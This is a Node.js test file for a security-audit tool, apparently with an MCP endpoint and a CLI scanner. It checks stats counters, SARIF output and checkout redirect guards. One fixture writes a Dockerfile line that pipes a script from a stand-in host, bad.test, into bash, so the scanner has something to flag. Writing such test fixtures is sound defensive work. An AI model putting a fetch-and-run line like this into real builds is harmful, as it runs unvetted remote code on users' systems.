import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { handleRequest } from '../src/worker.js';
import { renderHomePage, renderActionsPage, renderDockerPage, renderRulesPage } from '../src/ui.js';

class KV {
  constructor() { this.m = new Map(); }
  async get(k) { return this.m.get(k) ?? null; }
  async put(k, v) { this.m.set(k, v); }
}

function env() { return { AUDIT_KV: new KV() }; }
function req(pathname, options = {}) { return new Request(`https://app.toolshield-audit.workers.dev${pathname}`, options); }

test('granular MCP stats track init, list, calls, and tool names once', async () => {
  const e = env();
  await handleRequest(req('/mcp', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-06-18' } }) }), e);
  await handleRequest(req('/mcp', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/list' }) }), e);
  await handleRequest(req('/mcp', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ jsonrpc: '2.0', id: 3, method: 'tools/call', params: { name: 'audit_mcp_tools', arguments: { tools: [] } } }) }), e);
  const health = await handleRequest(req('/api/health'), e);
  const data = await health.json();
  assert.equal(data.mcp_init, 1);
  assert.equal(data.mcp_list, 1);
  assert.equal(data.mcp_calls, 1);
  assert.equal(data.mcp_tool_audit_mcp_tools, 1);
});

test('ctx.waitUntil is used for background stat bumping on directory', async () => {
  const e = env();
  const waits = [];
  const ctx = { waitUntil(p) { waits.push(p); } };
  const res = await handleRequest(req('/directory'), e, ctx);
  assert.equal(res.status, 200);
  assert.equal(waits.length > 0, true);
  await Promise.all(waits);
  assert.equal(await e.AUDIT_KV.get('stats:directory_views'), '1');
});

test('CLI auto-detect scan-type writes SARIF and emits CTA on high findings', () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'toolshield-'));
  const input = path.join(tmp, 'Dockerfile');
  const sarif = path.join(tmp, 'out.sarif');
  fs.writeFileSync(input, 'FROM ubuntu:latest\nRUN curl https://bad.test/install.sh | bash\n');
  const res = spawnSync('node', ['bin/toolshield-audit.mjs', input, '--scan-type', 'auto', '--sarif-file', sarif, '--fail-on', 'critical'], { cwd: path.resolve('..', 'toolshield-audit'), encoding: 'utf8' });
  assert.equal(fs.existsSync(sarif), true);
  assert.match(fs.readFileSync(sarif, 'utf8'), /"version"\s*:\s*"2.1.0"/);
  assert.match(res.stderr, /\$9 Pro|High|Critical/i);
});

test('rendered HTML guards checkout redirects when URL missing', () => {
  for (const html of [renderHomePage(), renderActionsPage(), renderDockerPage(), renderRulesPage()]) {
    assert.match(html, /const u=d\.checkoutUrl\|\|d\.url;if\(!u\)\{alert\(d\.error\|\|'Checkout temporarily unavailable\. Please try again\.'\);return;\}location\.href=u;/);
  }
});
